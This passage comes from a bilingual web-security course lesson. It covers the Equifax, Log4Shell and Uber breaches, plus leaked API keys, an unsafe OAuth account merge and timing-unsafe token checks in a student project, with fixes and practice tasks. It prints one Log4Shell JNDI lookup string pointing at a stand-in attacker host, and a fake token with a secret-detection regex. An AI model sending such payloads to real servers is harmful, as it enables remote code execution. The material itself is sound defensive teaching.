  <li><strong>"Your Next.js frontend needs data from a paid third-party API. Why shouldn't you put the key in <code>NEXT_PUBLIC_API_KEY</code>, and what do you build instead?"</strong><br><em>Concise winning answer:</em> Any variable prefixed with <code>NEXT_PUBLIC_</code> is compiled directly into the public JavaScript bundle sent to every user's browser — anyone opening DevTools can copy the key and abuse your quota or bill, and rotating the key forces a full frontend rebuild. Instead, create a backend proxy endpoint (for example <code>/api/v1/gifs</code>) that stores the key strictly in server-side runtime environment variables and rotates via container restart — <em>and</em> protect the proxy itself against quota abuse with rate limiting (such as <code>express-rate-limit</code>), user authentication where possible, strict validation of the <code>q</code> parameter, server-side caching (Map/Redis), and spending caps/alerts at the provider. Finally, any key that ever appeared in a public JS bundle must be treated as already leaked — revoke and rotate it immediately, do not just move it behind the proxy.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
  <li>Save Demo 1 as <code>01-lo-khoa-va-proxy.mjs</code> and run <code>node 01-lo-khoa-va-proxy.mjs</code>. Add a fourth line to <code>leakedCommitDiff</code> containing a fake GitHub token like <code>+GITHUB_TOKEN=ghp_1234567890abcdefghijklmnop</code> and add a matching rule to <code>secretPatterns</code> (pattern <code>/ghp_[A-Za-z0-9]{20,}/</code>). Re-run and verify your new rule prints an <code>[ALERT]</code> line.</li>
  <li>Save Demo 2 as <code>02-so-bi-mat-va-oauth.mjs</code> and run <code>node 02-so-bi-mat-va-oauth.mjs</code>. Now add a second test case for a user whose email was <strong>already verified</strong> (<code>emailVerified: true</code>) before signing in with Google: verify that <code>mergeOAuthSafe</code> keeps their valid password intact while still wiping the password on an unverified account.</li>
  <li>Save Demo 3 as <code>03-kiem-tra-loi-sinh-vien.mjs</code> and run <code>node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</code>. Deliberately remove <code>if (a.length !== b.length) return false;</code> inside <code>safeTokenEqual</code>, re-run the test to watch it fail with a <code>RangeError</code> on the <code>'short'</code> case, then restore the length guard and confirm all 3 tests turn green.</li>
  <li>Check one of your own local Git projects (on your own machine only): inspect <code>.gitignore</code> to confirm <code>.env</code> is listed, and write down your target weekly pace from the table above (Stage 1 goal date + weekly hours).</li>
</ol>
<p><strong>Done when:</strong> your modified <code>01-lo-khoa-va-proxy.mjs</code> raises 4 <code>[ALERT]</code> lines including the GitHub token pattern, <code>02-so-bi-mat-va-oauth.mjs</code> distinguishes verified vs. unverified OAuth merges, <code>03-kiem-tra-loi-sinh-vien.mjs</code> fails when you remove the length guard and returns <code>pass 3, fail 0</code> once restored, and your own repo's <code>.gitignore</code> excludes <code>.env</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CVE (Common Vulnerabilities and Exposures)</span><span class="v">A standardized public identifier assigned to a specific known security vulnerability (for example CVE-2017-5638 for Equifax/Struts or CVE-2021-44228 for Log4Shell).</span></div>
  <div class="kv"><span class="k">CVSS (Common Vulnerability Scoring System)</span><span class="v">An open framework rating vulnerability severity from 0.0 to 10.0 to help teams prioritize patching (Log4Shell scored 10.0).</span></div>
  <div class="kv"><span class="k">RCE (Remote Code Execution)</span><span class="v">A critical vulnerability class that allows an attacker across the network to run arbitrary code or operating-system commands on the target server.</span></div>
  <div class="kv"><span class="k">Transitive dependency</span><span class="v">A library your project did not install directly, but pulled in automatically because one of your direct dependencies requires it.</span></div>
  <div class="kv"><span class="k">Secret scanning</span><span class="v">Automated inspection of source code, commits, or CI logs using pattern and entropy rules to catch exposed keys and passwords.</span></div>
  <div class="kv"><span class="k">Key rotation</span><span class="v">Revoking an exposed or aged API key/password and replacing it with a freshly generated value without leaving the old one active.</span></div>
  <div class="kv"><span class="k">Pre-account hijacking</span><span class="v">An attack where someone pre-registers a victim's email before the victim signs up, then gains access after the victim logs in via OAuth and the app merges accounts unsafely.</span></div>
  <div class="kv"><span class="k">Constant-time comparison</span><span class="v">Comparing equal-length secrets in fixed time regardless of where bytes differ (using <code>crypto.timingSafeEqual</code> or <code>MessageDigest.isEqual</code>; pair with fixed-length tokens or SHA-256/HMAC digests so length does not leak).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Headline breaches like Equifax (2017, CVE-2017-5638), Log4Shell (2021, CVE-2021-44228), and Uber (2016) did not require exotic tricks — they stemmed from unpatched dependencies, blind monitoring, missing MFA, and credentials left inside Git repositories.</li>
  <li>Student production projects hit the exact same classes of bugs: baking API keys into <code>NEXT_PUBLIC_*</code> bundles, merging OAuth into unverified accounts without wiping old passwords, comparing secrets with <code>===</code>, and relying on stale privacy caches.</li>
  <li>If a secret ever reaches GitHub or a public JS bundle, deleting the file or adding a proxy later is not enough — <strong>revoke and rotate the key first</strong>, audit usage logs, clean history, and add automated secret scanning.</li>
  <li>Backend proxies keep third-party API keys on the server (pair them with rate limiting, auth, parameter validation, and server-side caching); <code>crypto.timingSafeEqual</code> (Node) and <code>MessageDigest.isEqual</code> (Java) provide constant-time checks for equal-length secrets.</li>
  <li>Follow the 4-stage roadmap (Foundation &amp; Input → Doors &amp; Browser → Server &amp; Supply Chain → Operations &amp; Capstone) and the 4-step lesson loop (Read → Break locally → Fix &amp; test → Milestone &amp; Quiz) so you build real skill without getting overwhelmed.</li>
  <li>Next up: <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> launches your safe, isolated Docker lab on <code>127.0.0.1</code> so you can practice every chapter hands-on.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Next lesson · 0.1 — A safe lab: a deliberately vulnerable app in Docker</span><span class="lc-sub">Spin up OWASP Juice Shop strictly on localhost and learn the safety rules for local security practice.</span></span>
</a>
<a class="link-card" href="https://nvd.nist.gov/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂️</span>
  <span class="lc-body"><span class="lc-title">NIST National Vulnerability Database (NVD)</span><span class="lc-sub">Search official records for CVE-2017-5638 (Equifax/Struts) and CVE-2021-44228 (Log4Shell), complete with CVSS scores and vendor advisories.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 — Official Project</span><span class="lc-sub">Review how A03:2025 Software Supply Chain Failures, A07:2025 Authentication Failures, and A09:2025 Logging &amp; Alerting Failures map to real breaches.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cheat Sheet Series</span><span class="lc-sub">Actionable developer guides for secrets management, dependency hygiene, authentication, and secure logging.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Free interactive labs to complement every stage of this course with extra hands-on practice.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Express.js — Production Security Best Practices</span><span class="lc-sub">Official hardening checklist for Node.js/Express backends including dependency audits and safe defaults.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference Documentation</span><span class="lc-sub">Official security reference for Java/Spring Boot developers covering authentication, authorization, and headers.</span></span>
</a>
<a class="link-card" href="/courses/git">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Related course · Git &amp; GitHub</span><span class="lc-sub">Pair with Chapter 7 when mastering <code>.gitignore</code>, history cleanup, and repository safety.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Related course · DevSecOps: Security in CI/CD</span><span class="lc-sub">Automate secret scanning, dependency checks, and security gates in every pull request.</span></span>
</a>
<a class="link-card" href="/courses/incident-response">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Related course · Incident Response &amp; SRE On-call</span><span class="lc-sub">Go deeper into handling real production alerts, key rotation under pressure, and blameless post-mortems.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bắt đầu tại đây (2/2)</span>
<h2>Những vụ lộ lọt lớn đều bắt đầu từ lỗi rất đời thường — và một lộ trình rõ ràng giúp bạn không lạc hướng</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, bạn đã có mô hình tư duy năm lớp, biết lịch sử OWASP Top 10 từ năm 2003 tới bản 2025, và tự tay chạy hai demo phá–vá đầu tiên trên máy. Bài này đi tiếp nửa còn lại mà phần lớn tài liệu hay bỏ qua: mổ xẻ các vụ lộ lọt thật có nguồn chính thống, soi kỹ những sai lầm sinh viên lặp đi lặp lại ở mọi đồ án, chạy thêm ba demo thực tế (lộ khoá API, lỗi gộp tài khoản OAuth, và so sánh bí mật theo thời gian hằng), rồi chốt một lộ trình học bốn chặng để bạn đi hết mười một chương mà không bị choáng.</p>
<p>Học xong bài này, bạn sẽ bước thẳng sang <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> để dựng một ứng dụng thử cố ý có lỗ hổng trong Docker trên chính máy tính của mình, học <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a> về mô hình hoá mối đe doạ trong 20 phút trước khi viết code, hoàn thành <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> (kèm Mốc dự án 0) và làm <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</p>

<h3>Ba vụ lộ lọt có nguồn chính thống — và lỗi rất đời thường phía sau</h3>
<p>Hãy tưởng tượng ba tai nạn rất đời thường ở một nhà kho: người quản lý bỏ quên thông báo triệu hồi ổ khoá cửa trước suốt hai tháng, một nhân viên lỡ để chìa khoá két dự phòng trong hộp đồ thất lạc ngoài sảnh, và anh bảo vệ trực đêm cứ thấy mẩu giấy viết tay dán ngoài thùng hàng là răm rắp làm theo. Chẳng tình huống nào cần đến "siêu tin tặc trong phim" — nhưng đúng ba kiểu sơ suất đó đã tạo nên những vụ lộ lọt bảo mật web lớn nhất lịch sử.</p>
<p>Ở Bài 0.8, bạn đã gặp <strong>MOVEit Transfer (2023)</strong> và <strong>Capital One (2019)</strong>. Dưới đây là ba sự cố có nguồn kiểm chứng khác mà mọi lập trình viên backend (dù viết Node.js hay Spring Boot) đều nên nắm chắc — vì mỗi vụ đều nối thẳng tới thói quen viết code hằng ngày của bạn.</p>

<h4>1. Equifax (2017) — CVE-2017-5638: một thư viện quên vá cộng một hệ thống báo động bị mù</h4>
<p><strong>Chuyện gì đã xảy ra (nguồn: báo cáo GAO-18-559 của Văn phòng Trách nhiệm Chính phủ Hoa Kỳ, báo cáo năm 2018 của Uỷ ban Giám sát Hạ viện Hoa Kỳ, NVD):</strong> Equifax, một trong những cơ quan chấm điểm tín dụng người tiêu dùng lớn nhất nước Mỹ, vận hành cổng khiếu nại trực tuyến viết bằng <strong>Apache Struts 2</strong> (một framework web Java phổ biến). Ngày <strong>7/3/2017</strong>, Apache công bố một lỗ hổng nghiêm trọng mang mã <strong>CVE-2017-5638</strong> (<strong>CVE</strong> — Common Vulnerabilities and Exposures, mã định danh chuẩn toàn cầu gắn cho từng lỗ hổng bảo mật đã công bố). Lỗi nằm trong bộ phân tích tệp tải lên Jakarta Multipart của Struts: kẻ tấn công chỉ cần nhét biểu thức độc hại vào tiêu đề HTTP <code>Content-Type</code> là có thể đạt <strong>Remote Code Execution (RCE — thực thi mã từ xa)</strong>, tức chạy lệnh hệ điều hành tuỳ ý ngay trên máy chủ. Apache phát hành bản vá ngay lập tức, và US-CERT phát cảnh báo vào ngày hôm sau.</p>
<p>Equifax có chạy quét nội bộ để tìm máy chủ dùng bản Struts lỗi, nhưng lượt quét lại <em>bỏ sót đúng cổng khiếu nại này</em>. Từ khoảng ngày <strong>10–13/5/2017</strong> (theo báo cáo GAO), kẻ tấn công khai thác cổng chưa vá đó, di chuyển vào mạng bên trong và âm thầm rút dữ liệu suốt hơn hai tháng. Tệ hơn nữa, một chứng chỉ kiểm tra lưu lượng SSL/TLS trên thiết bị giám sát mạng của Equifax đã <em>hết hạn nhiều tháng trước đó</em>. Thiết bị giám sát dùng đúng chứng chỉ này để giải mã lưu lượng HTTPS rồi soi dấu hiệu bất thường; khi chứng chỉ hết hạn, thiết bị không thể giải mã được nữa, khiến toàn bộ lưu lượng mã hoá đi ra ngoài trôi qua mà không bị soi. Chỉ khi đội ngũ gia hạn chứng chỉ đó vào ngày <strong>29/7/2017</strong>, lưu lượng bất thường mới lập tức hiện lên log. Equifax tắt cổng vào ngày hôm sau và công bố sự cố ngày <strong>7/9/2017</strong>, ảnh hưởng khoảng <strong>147 triệu</strong> người tiêu dùng Mỹ (cùng người dùng ở Anh và Canada).</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Tháng 3/2017 · Có vá</span><span class="lz-t">Công bố CVE-2017-5638</span><span class="lz-d">Apache Struts 2 phát bản vá cho lỗi RCE qua <code>Content-Type</code>; các bot quét tự động trên Internet bắt đầu dò tìm máy chủ chưa vá.</span></div>
  <div class="lz-step"><span class="lz-k">Tháng 3–5 · Bỏ sót</span><span class="lz-t">Lượt quét bỏ quên cổng web</span><span class="lz-d">Đợt rà vá nội bộ bỏ sót cổng khiếu nại công khai do kiểm kê tài sản thiếu; kẻ tấn công bắt đầu khai thác vào khoảng 10–13/5/2017 (theo báo cáo GAO).</span></div>
  <div class="lz-step"><span class="lz-k">Tháng 5–7 · Âm thầm</span><span class="lz-t">Chứng chỉ giám sát hết hạn</span><span class="lz-d">Do chứng chỉ kiểm tra TLS hết hạn nên thiết bị giám sát không giải mã được HTTPS để soi, để lọt việc rút dữ liệu suốt hơn hai tháng.</span></div>
  <div class="lz-step"><span class="lz-k">Tháng 7–9 · Hậu quả</span><span class="lz-t">Phát hiện &amp; công bố</span><span class="lz-d">Vừa gia hạn chứng chỉ thì lưu lượng xấu lộ ngay; dữ liệu cá nhân nhạy cảm của khoảng 147 triệu người tiêu dùng đã bị sao chép.</span></div>
</div>
<p><strong>Bài học cho lập trình viên:</strong> Hãy để ý cách hai sơ suất vận hành rất đời thường xếp chồng lên nhau — quên vá thư viện phụ thuộc (<strong>A03:2025 Software Supply Chain Failures — Lỗi chuỗi cung ứng phần mềm</strong>, trước là A06:2021 Vulnerable and Outdated Components) cộng thêm giám sát hỏng (<strong>A09:2025 Security Logging and Alerting Failures — Lỗi ghi log và cảnh báo</strong>). Nắm rõ dự án đang dùng thư viện gì, vá CVE nghiêm trọng nhanh và kiểm tra hệ thống cảnh báo có thực sự kêu hay không sẽ cắt đứt chuỗi sự cố từ sớm (học sâu ở Chương 8 và Chương 9).</p>

<h4>2. Log4Shell (2021) — CVE-2021-44228: khi thư viện ghi log tự chạy chữ của người lạ</h4>
<p><strong>Chuyện gì đã xảy ra (nguồn: NVD, khuyến cáo CISA):</strong> Tháng <strong>12/2021</strong>, giới nghiên cứu bảo mật công bố lỗ hổng <strong>CVE-2021-44228</strong>, thường gọi là <strong>Log4Shell</strong>, nằm trong <strong>Apache Log4j 2</strong> (các bản từ <code>2.0-beta9</code> đến <code>2.14.1</code>) — một trong những thư viện ghi log Java được dùng rộng rãi nhất thế giới. Lỗ hổng nhận điểm mức độ nghiêm trọng tối đa: <strong>CVSS 10.0</strong> (<strong>CVSS</strong> — Common Vulnerability Scoring System, thang chấm mức độ nguy hiểm của lỗ hổng từ 0.0 đến 10.0).</p>
<p>Vì sao nó lại khủng khiếp đến vậy? Mặc định, Log4j 2 hỗ trợ cú pháp tra cứu động ngay bên trong nội dung log. Nếu kẻ tấn công gửi một yêu cầu HTTP có tiêu đề <code>User-Agent</code> hoặc ô tìm kiếm chứa chuỗi dạng <code>&#36;{jndi:ldap://attacker.example/payload}</code>, và máy chủ chỉ đơn giản ghi chuỗi đó vào file log để debug, Log4j 2 sẽ tự diễn giải chuỗi này, kết nối ra máy chủ của kẻ tấn công qua JNDI (Java Naming and Directory Interface — giao diện tra cứu dịch vụ của Java) rồi tải và chạy mã từ xa trên máy chủ.</p>
<p>Cú sốc lớn nhất với giới lập trình viên là <strong>rất nhiều đội phát triển thậm chí không biết mình đang dùng Log4j 2</strong>. Họ chưa từng tự tay viết dòng nào gọi Log4j — nó bị kéo vào ngầm dưới dạng <strong>transitive dependency (thư viện phụ thuộc bắc cầu</strong> — tức thư viện mà một gói bạn cài lại tự kéo theo ở tầng dưới, ví dụ SDK doanh nghiệp, công cụ tìm kiếm hay plugin Java). <strong>Cách vá cụ thể:</strong> nâng Log4j 2 lên bản đã vá đầy đủ (<code>2.17.1</code> trở lên với Java 8; các bản vá sớm <code>2.15</code> và <code>2.16</code> chưa vá triệt để và phát sinh thêm lỗ hổng), đồng thời chạy <code>mvn dependency:tree</code> (hoặc <code>npm ls</code> với Node.js) để tra xem gói có bị kéo ngầm qua thư viện khác hay không. Lưu ý rằng cờ JVM <code>log4j2.formatMsgNoLookups=true</code> chỉ là biện pháp giảm nhẹ tạm thời — nâng cấp lên bản vá mới là cách xử lý gốc. Sự cố đó đẩy nhu cầu quản lý chuỗi cung ứng phần mềm và lập <strong>SBOM (Software Bill of Materials — bảng kê toàn bộ thư viện trực tiếp lẫn bắc cầu)</strong> lên ưu tiên hàng đầu, góp phần định hình nhóm <strong>A03:2025 Software Supply Chain Failures</strong> của OWASP Top 10:2025 (đi kèm <strong>A05:2025 Injection</strong>, trước là A03:2021).</p>

<h4>3. Lộ khoá API &amp; mật khẩu trên GitHub: từ lệnh <code>git push</code> đến lúc mất quyền chỉ tính bằng phút</h4>
<p>Hằng ngày, rất nhiều lập trình viên vô tình commit tệp <code>.env</code>, chuỗi kết nối cơ sở dữ liệu, khoá truy cập đám mây hay API key trả phí vào Git rồi đẩy lên GitHub. Trên <strong>kho mã công khai (public repository)</strong>, các bot tự động theo dõi liên tục luồng sự kiện công khai của GitHub, quét từng đoạn diff vừa đẩy lên bằng các mẫu nhận diện và gom khoá bị lộ chỉ trong vài phút — rất lâu trước khi chính tác giả kịp nhận ra mình đẩy nhầm.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-9-bat-dau-khi-khong-co-a1.webp" alt="Minh hoạ một chiếc chìa khoá bí mật bị đẩy nhầm từ máy tính lên kho mã công khai, lập tức bị các bot tự động sao chép để mở cửa kho cơ sở dữ liệu."></p>
<p>Và cũng đừng nghĩ để <strong>kho riêng tư (private repository)</strong> là được phép nhúng cứng mật khẩu vào code. Trong sự cố <strong>Uber (2016)</strong> có hồ sơ rõ ràng (nguồn: công bố của Uỷ ban Thương mại Liên bang Hoa Kỳ FTC và Bộ Tư pháp Hoa Kỳ DOJ, công khai tháng 11/2017), kẻ tấn công đã dùng thông tin đăng nhập của kỹ sư Uber lấy được từ một vụ lộ khác để vào kho GitHub <em>riêng tư</em> không bật xác thực đa yếu tố (MFA). Vào được kho mã, chúng lấy luôn khoá AWS nhúng trong mã nguồn rồi truy cập kho lưu trữ Amazon S3, tải về dữ liệu của khoảng <strong>57 triệu</strong> hành khách và tài xế. Bài học hai mặt rất rõ ràng: luôn bật MFA và không dùng lại mật khẩu cho tài khoản GitHub/kho mã, <em>đồng thời</em> tuyệt đối không đặt khoá bí mật vào mã nguồn — dù kho công khai hay riêng tư.</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Phút 0 · Đẩy code</span><span class="lz-t"><code>git push</code> mang theo <code>.env</code></span><span class="lz-d">Một bạn trong nhóm gõ <code>git add .</code> khi chưa có <code>.env</code> trong <code>.gitignore</code> rồi đẩy commit chứa mật khẩu CSDL hoặc API key.</span></div>
  <div class="lz-step"><span class="lz-k">Phút 1–3 · Quét tự động</span><span class="lz-t">Bot soi luồng sự kiện công khai</span><span class="lz-d">Các bot chạy luật regex và độ ngẫu nhiên trên diff, trích xuất khoá và tự động gọi thử vào dịch vụ đám mây hoặc thanh toán.</span></div>
  <div class="lz-step"><span class="lz-k">Phút 5 · Hoảng loạn</span><span class="lz-t"><code>git rm .env</code> CHƯA ĐỦ</span><span class="lz-d">Xoá tệp ở commit thứ hai vẫn để nguyên tệp cũ trong lịch sử Git — và bot thì đã kịp chép bản sao về máy nó rồi.</span></div>
  <div class="lz-step"><span class="lz-k">Cách xử lý đúng</span><span class="lz-t">Thu hồi &amp; xoay khoá TRƯỚC</span><span class="lz-d">Vô hiệu hoá khoá lộ ngay lập tức, tạo khoá mới đưa vào biến môi trường khi chạy, kiểm log sử dụng, sau đó mới dọn lịch sử Git và bật quét bí mật.</span></div>
</div>

<table>
  <thead>
    <tr><th>Vụ lộ lọt có nguồn</th><th>Lỗi gốc đời thường</th><th>OWASP Top 10:2025 (2021)</th><th>Cách lập trình viên phòng</th><th>Học sâu ở khoá này</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Equifax (2017)</strong><br>CVE-2017-5638</td><td>Quên vá framework + lượt quét bỏ sót + chứng chỉ giám sát hết hạn</td><td>A03:2025 Chuỗi cung ứng (A06:2021) &amp; A09:2025 Log/Cảnh báo</td><td>Kiểm kê đủ thư viện, vá CVE nghiêm trọng sớm, kiểm tra cảnh báo hoạt động</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Ch 8 (Thư viện)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Ch 9 (Phát hiện)</a></td></tr>
    <tr><td><strong>Log4Shell (2021)</strong><br>CVE-2021-44228</td><td>Ghi dữ liệu người dùng vào thư viện log bắc cầu có tự chạy biểu thức</td><td>A03:2025 Chuỗi cung ứng (A06:2021) &amp; A05:2025 Injection (A03:2021)</td><td>Giữ lockfile/SBOM, rà gói phụ thuộc bắc cầu, coi nội dung log là dữ liệu chưa tin</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Ch 8 (SBOM)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Ch 9 (Log an toàn)</a></td></tr>
    <tr><td><strong>Lộ khoá GitHub / Uber (2016)</strong></td><td>Dùng lại mật khẩu không bật MFA + lưu khoá API/đám mây trong kho Git (công khai lẫn riêng tư)</td><td>A07:2025 Authentication Failures (A07:2021; CWE-798 hard-coded credentials) &amp; A02:2025 Security Misconfiguration (A05:2021)</td><td>Bật MFA cho GitHub, chỉ nạp bí mật qua biến môi trường/secret manager, chặn commit bằng gitleaks, xoay khoá khi lộ</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Ch 7 (Bí mật &amp; Git)</a></td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — “Em lỡ đẩy <code>.env</code> lên GitHub, nhưng em chạy ngay <code>git rm .env</code> rồi push thêm một commit mới là xoá sạch rồi đúng không?”</strong> Sai ở cả hai điểm. Thứ nhất, Git lưu toàn bộ ảnh chụp của mọi commit cũ, nên bất kỳ ai gõ <code>git log -p</code> (hoặc mở đúng mã commit trước đó trên GitHub) vẫn đọc nguyên mật khẩu của bạn trong một giây. Thứ hai, với kho công khai, bot thường đã kịp thu gom khoá trước khi bạn gõ xong lệnh <code>git rm</code>. Luật vàng: <strong>hễ bí mật đã từng chạm lên kho từ xa thì coi như đã lộ vĩnh viễn</strong> — phải thu hồi và xoay (rotate) khoá <em>trước tiên</em>, rồi mới sửa <code>.gitignore</code>, dọn lịch sử Git nếu cần và bật quét bí mật tự động trong CI (Chương 7).</p></div>

<h3>Không cần tới tập đoàn lớn — ba lỗi thật từ một dự án sinh viên đang chạy thực tế</h3>
<p>Đọc chuyện Equifax hay Uber rất dễ sinh tâm lý: <em>“Đó là tập đoàn Mỹ hàng trăm triệu người dùng, chứ đồ án trường hay web chạy VPS nhỏ của mình chắc không dính mấy lỗi kỳ quặc vậy đâu.”</em> Ở Bài 0.8, bạn đã thấy hai sự cố thật của một dự án sinh viên đang chạy thực tế (quên kiểm <code>roleVersion</code> trên tuyến REST và ký sẵn URL tải tệp tin nguyên kiểu client khai). Dưới đây là <strong>ba sự cố có thật khác</strong> từ đúng sổ lỗi nội bộ của dự án sinh viên đó (giữ ẩn danh, kể đúng mức nghiêm trọng thực tế):</p>
<div class="note-ct"><strong>Ba sự cố thật khác từ một dự án sinh viên đang chạy thực tế:</strong>
<ul>
  <li><strong>Sự cố 1 (02/07/2026 — khoá API bên thứ ba bị đóng cứng vào mã gửi xuống trình duyệt):</strong> Tính năng chọn ảnh động (GIF picker) trên frontend Next.js gọi thẳng API của bên thứ ba từ trình duyệt bằng biến môi trường đặt tên đầu <code>NEXT_PUBLIC_</code>. Vì mọi biến <code>NEXT_PUBLIC_*</code> đều bị trình đóng gói nhúng thẳng vào mã JavaScript công khai lúc build, khoá API đã đi thẳng xuống trình duyệt của mọi khách truy cập — và hễ lúc build thiếu biến này, mã lại tự rớt về khoá thử nghiệm công khai đã bị thu hồi khiến tính năng báo lỗi <code>403</code>. <em>Cách sửa:</em> đưa lời gọi đi qua một <strong>backend proxy (cổng trung gian phía máy chủ</strong>, tuyến <code>/api/v1/gifs</code>) có giới hạn tần suất và kiểm tham số đầu vào, giữ khoá API thuần tuý trong biến môi trường lúc chạy ở server, lưu đệm (cache) kết quả, và khi cần đổi khoá chỉ việc khởi động lại container mà không cần build lại frontend. Đặc biệt lưu ý: khoá đã từng nằm trong gói JS công khai thì coi như đã lộ — phải <strong>thu hồi và xoay khoá ngay lập tức</strong>, đừng chỉ chuyển nguyên khoá cũ sang proxy.</li>
  <li><strong>Sự cố 2 (15/11/2026 — gộp đăng nhập OAuth vào tài khoản chưa xác thực email + so token bằng <code>===</code>):</strong> Lỗi này <em>được phát hiện lúc đọc rà soát mã, chưa ghi nhận bị khai thác ngoài thực tế</em>. Nếu kẻ xấu đăng ký trước bằng email của người khác kèm mật khẩu của hắn, đăng nhập mật khẩu lúc đầu bị chặn đúng bằng lỗi <code>EMAIL_NOT_VERIFIED</code>. Tuy nhiên, khi chủ thật của email đó đăng nhập bằng Google, Facebook hoặc Apple (OAuth), hàm <code>oauthRegister</code> gộp vào tài khoản cùng email, bật <code>emailVerified: true</code> nhưng lại <em>giữ nguyên mật khẩu cũ</em> của kẻ lập trước — tạo ra lỗ hổng <strong>pre-account hijacking (chiếm tài khoản từ trước khi chủ thật đăng ký)</strong>. Trong cùng đợt rà soát, tuyến nội bộ <code>/role</code> còn so header <code>X-Internal-Token</code> bằng toán tử <code>===</code> thường (có nguy cơ rò dần bí mật qua thời gian phản hồi). <em>Cách sửa:</em> khi gộp OAuth vào tài khoản <em>chưa xác thực</em> thì đặt <code>password: null</code> (tài khoản đã xác thực thì giữ nguyên), thay <code>===</code> bằng <code>crypto.timingSafeEqual</code> (so độ dài byte trước), và viết test chạy trên CSDL thật.</li>
  <li><strong>Sự cố 3 (13/11/2026 &amp; 15/11/2026 — bộ nhớ đệm quyền riêng tư bị cũ khi ngắt kết nối, và lệch luật kiểm dữ liệu giữa app với máy chủ):</strong> Ở tính năng nhắn tin thời gian thực, khi người dùng A chặn B ngay giữa phiên rồi đóng ứng dụng, B vẫn nhận được thông báo “A vừa offline” vì sự kiện ngắt kết nối phát cho danh sách người nhận đã chốt sẵn từ lúc mới nối mạng (danh sách cũ chưa biết chuyện vừa chặn). <em>Cách sửa:</em> lọc lại quyền riêng tư ngay tại thời điểm ngắt kết nối (lỗi thì không phát). Ở một sự cố khác trên ứng dụng di động, màn hình đăng ký cho phép gửi mật khẩu 8 ký tự trong khi máy chủ đòi 12 ký tự kèm chữ hoa, chữ thường, số và ký hiệu — cho thấy hai bản luật kiểm riêng rẽ ở client và server rất dễ lệch nhau.</li>
</ul>
</div>
<p>Hãy thử đặt câu hỏi <strong>“nếu… thì sao?”</strong> ngay với đồ án kỳ này hoặc đợt thực tập OJT sắp tới của bạn:</p>
<ul>
  <li><strong>Nếu</strong> một bạn trong nhóm SWP391 đẩy nhầm <code>.env</code> chứa chuỗi kết nối PostgreSQL đám mây hoặc API key trả phí lên GitHub ngay sát đêm bảo vệ thì sao? Chỉ trong vài phút, bot tự động có thể xoá sạch dữ liệu thử nghiệm hoặc chạy hết hạn mức thẻ của bạn.</li>
  <li><strong>Nếu</strong> anh hướng dẫn ở đợt thực tập OJT giao bạn thêm nút “Đăng nhập bằng Google” bên cạnh đăng nhập email/mật khẩu, và bạn gộp theo email mà quên kiểm cờ <code>email_verified</code> mà nhà cung cấp OAuth trả về (hoặc quên xoá mật khẩu cũ của tài khoản nội bộ chưa xác thực) thì sao? Bạn vừa vô tình đưa lỗ hổng chiếm tài khoản từ trước lên sản phẩm công ty.</li>
  <li><strong>Nếu</strong> bạn lưu tạm quyền hạn hoặc danh sách chặn của người dùng vào bộ nhớ lúc mới kết nối mà không kiểm lại khi admin hạ quyền hoặc có người bấm chặn thì sao? Người đã bị thu quyền vẫn tiếp tục thấy sự kiện riêng tư cho tới khi server khởi động lại.</li>
</ul>

<h3>Sáu sai lầm sinh viên lặp lại ở mọi đồ án — và những cách vá tưởng đủ mà chưa đủ</h3>
<p>Qua các đồ án nhóm ở trường (như SWP391), dự án tự deploy trên VPS cá nhân và những Pull Request đầu tiên khi đi thực tập, có đúng sáu sai lầm cứ lặp đi lặp lại:</p>
<ol>
